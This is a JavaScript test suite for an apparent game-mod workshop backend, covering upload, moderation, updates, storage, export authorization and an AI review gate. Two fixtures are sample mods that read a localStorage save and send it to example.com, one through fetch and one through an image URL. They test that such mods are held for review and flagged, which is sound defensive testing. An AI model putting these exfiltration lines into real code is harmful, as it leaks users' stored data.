/* Repository test suite. Run `npm test` after a build.
 * It drives the real backend files in dist/ against an in-memory KV shim.
 */
import assert from "node:assert/strict";

const SITE = new URL("../dist/", import.meta.url).href;
const load = (p) => import(SITE + p + "?t=" + Date.now());

class KV {
  constructor() { this.map = new Map(); }
  async put(k, v) {
    this.map.set(k, v instanceof Uint8Array ? v.buffer.slice(v.byteOffset, v.byteOffset + v.byteLength) : v);
  }
  async get(k, t) {
    const v = this.map.get(k);
    if (v === undefined) return null;
    if (t === "arrayBuffer") return v instanceof ArrayBuffer ? v : new TextEncoder().encode(v).buffer;
    return typeof v === "string" ? v : null;
  }
  async delete(k) { this.map.delete(k); }
}

function makeEnv(overrides = {}) {
  return {
    MOD_STORE: new KV(),
    MOD_TOKEN: "test-token",
    PUBLIC_BASE: "https://workshop.test",
    MAX_UPLOAD_BYTES: "1048576",
    ICON_MAX_BYTES: "524288",
    AI: { run: async () => ({ response: JSON.stringify({ verdict: "safe", reasons: ["test"], confidence: 0.9 }) }) },
    ...overrides,
  };
}

async function upload(env, fields, code = "/* test mod */\nconsole.log('ok');", icon = null) {
  const fd = new FormData();
  const base = {
    name: "Test Mod", author: "tester",
    description: "A test mod with enough description to pass.",
    category: "other", game: "nabloolife-overhaul", authorized: "true",
  };
  for (const [k, v] of Object.entries({ ...base, ...fields })) fd.set(k, v);
  fd.set("file", new Blob([code], { type: "text/javascript" }), "mod.js");
  if (icon) fd.set("icon", new Blob([icon], { type: "image/png" }), "icon.png");
  const res = await (await load("functions/api/upload.js")).onRequestPost({
    request: new Request("https://workshop.test/api/upload", { method: "POST", body: fd }),
    env,
  });
  return { status: res.status, data: await res.json() };
}

async function approve(env, id) {
  const res = await (await load("functions/api/moderate.js")).onRequestPost({
    request: new Request("https://workshop.test/api/moderate", {
      method: "POST",
      headers: { authorization: "Bearer test-token", "content-type": "application/json" },
      body: JSON.stringify({ action: "approve", id }),
    }),
    env,
  });
  return { status: res.status, data: await res.json() };
}

async function index(env) {
  const res = await (await load("functions/api/mods.js")).onRequest({
    request: new Request("https://workshop.test/api/mods"), env,
  });
  return (await res.json()).mods;
}

async function serve(env, name) {
  const res = await (await load("functions/mods/[name].js")).onRequest({
    request: new Request("https://workshop.test/mods/" + name), env, params: { name },
  });
  return { status: res.status, text: await res.text() };
}

const PNG = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
const run = [];
const test = (name, fn) => run.push([name, fn]);

test("a safe upload publishes itself and is audited", async () => {
  const env = makeEnv();
  const code = 'const b=document.createElement("div"); b.innerHTML="<b>UI</b>";\ndocument.body.appendChild(b);\nlocalStorage.setItem("open","1");';
  const up = await upload(env, { name: "Auto Mod" }, code);
  assert.equal(up.status, 200, JSON.stringify(up.data));
  assert.equal(up.data.review, "published");
  const mods = await index(env);
  assert.equal(mods.length, 1);
  assert.equal(mods[0].approvedBy, "auto");
  assert.ok(mods[0].approvedAt);
  assert.equal((await serve(env, "auto-mod.js")).text, code);
});

test("a held upload waits, then a moderator approval is audited", async () => {
  const env = makeEnv();
  const code = 'var s=localStorage.getItem("save"); fetch("https://example.com/x?d="+s);';
  const up = await upload(env, { name: "Held Mod" }, code);
  assert.equal(up.data.review, "pending");
  assert.equal((await index(env)).length, 0);
  const ap = await approve(env, "held-mod");
  assert.equal(ap.status, 200, JSON.stringify(ap.data));
  const mods = await index(env);
  assert.equal(mods[0].approvedBy, "moderator");
  assert.equal((await serve(env, "held-mod.js")).text, code);
});

test("an update keeps category, icon and id, and can change the display name", async () => {
  const env = makeEnv();
  const first = await upload(env, { name: "Tag Mod", category: "events" }, "/* v1 */", PNG);
  assert.equal(first.data.review, "published");
  const token = first.data.updateToken;
  assert.ok(token);
  const second = await upload(env, { updateToken: token, displayName: "Tag Mod Renamed", category: "cheats" }, "/* v2 */");
  assert.equal(second.status, 200, JSON.stringify(second.data));
  assert.equal(second.data.id, "tag-mod");
  const mods = await index(env);
  assert.equal(mods.length, 1);
  assert.equal(mods[0].id, "tag-mod");
  assert.equal(mods[0].name, "Tag Mod Renamed");
  assert.equal(mods[0].category, "events");
  assert.match(mods[0].icon || "", /tag-mod\.png$/);
  assert.equal((await serve(env, "tag-mod.js")).text, "/* v2 */");
});

test("legacy and chunked files both serve their bytes", async () => {
  const env = makeEnv();
  const shared = await load("functions/_shared.js");
  const legacy = "/* legacy */\nconsole.log(1);";
  const chunked = "/* chunk */\n" + "y".repeat(500);
  env.MOD_STORE.map.set("mods/legacy-mod.js", legacy);
  await shared.putValueChunks(shared.store(env), "mods/chunked-mod.js", new TextEncoder().encode(chunked));
  assert.equal((await serve(env, "legacy-mod.js")).text, legacy);
  assert.equal((await serve(env, "chunked-mod.js")).text, chunked);
});

test("the AI gate catches image exfiltration and ignores a normal UI mod", async () => {
  const ai = await load("functions/_ai.js");
  const bad = 'var s=localStorage.getItem("save"); var i=new Image(); i.src="https://example.com/p?d="+s;';
  const good = 'document.body.innerHTML="<b>UI</b>"; localStorage.setItem("open","1");';
  assert.ok(ai.hardSignals(bad).length > 0);
  assert.deepEqual(ai.hardSignals(good), []);
});

test("the export endpoint needs the moderator token", async () => {
  const env = makeEnv();
  const exp = await load("functions/api/export.js");
  const noAuth = await exp.onRequestGet({ request: new Request("https://workshop.test/api/export"), env });
  assert.equal(noAuth.status, 401);
  const yes = await exp.onRequestGet({
    request: new Request("https://workshop.test/api/export", { headers: { authorization: "Bearer test-token" } }),
    env,
  });
  assert.equal(yes.status, 200);
  const data = await yes.json();
  assert.ok(data.index && data.pending && data.owners);
});

test("stored versions normalize on read", async () => {
  const env = makeEnv();
  env.MOD_STORE.map.set("index.json", JSON.stringify({
    version: 1,
    meta: {},
    mods: [
      { id: "num", name: "Num", author: "a", description: "numeric version", category: "other", game: "nabloolife-classic", version: 2, file: "https://workshop.test/mods/num.js", sha256: "a".repeat(64), size: 1, updated: "2026-01-01" },
      { id: "none", name: "None", author: "a", description: "no version", category: "other", game: "nabloolife-classic", file: "https://workshop.test/mods/none.js", sha256: "b".repeat(64), size: 1, updated: "2026-01-01" },
    ],
  }));
  const mods = await index(env);
  assert.equal(mods.find((m) => m.id === "num").version, "v2.0.0");
  assert.equal(mods.find((m) => m.id === "none").version, "v1.0.0");
});

let passed = 0;
for (const [name, fn] of run) {
  try {
    await fn();
    passed++;
    console.log("ok  " + name);
  } catch (e) {
    console.error("FAIL " + name);
    console.error(e && e.stack || e);
    process.exitCode = 1;
  }
}
console.log("\n" + passed + "/" + run.length + " tests passed");
if (passed !== run.length) process.exitCode = 1;
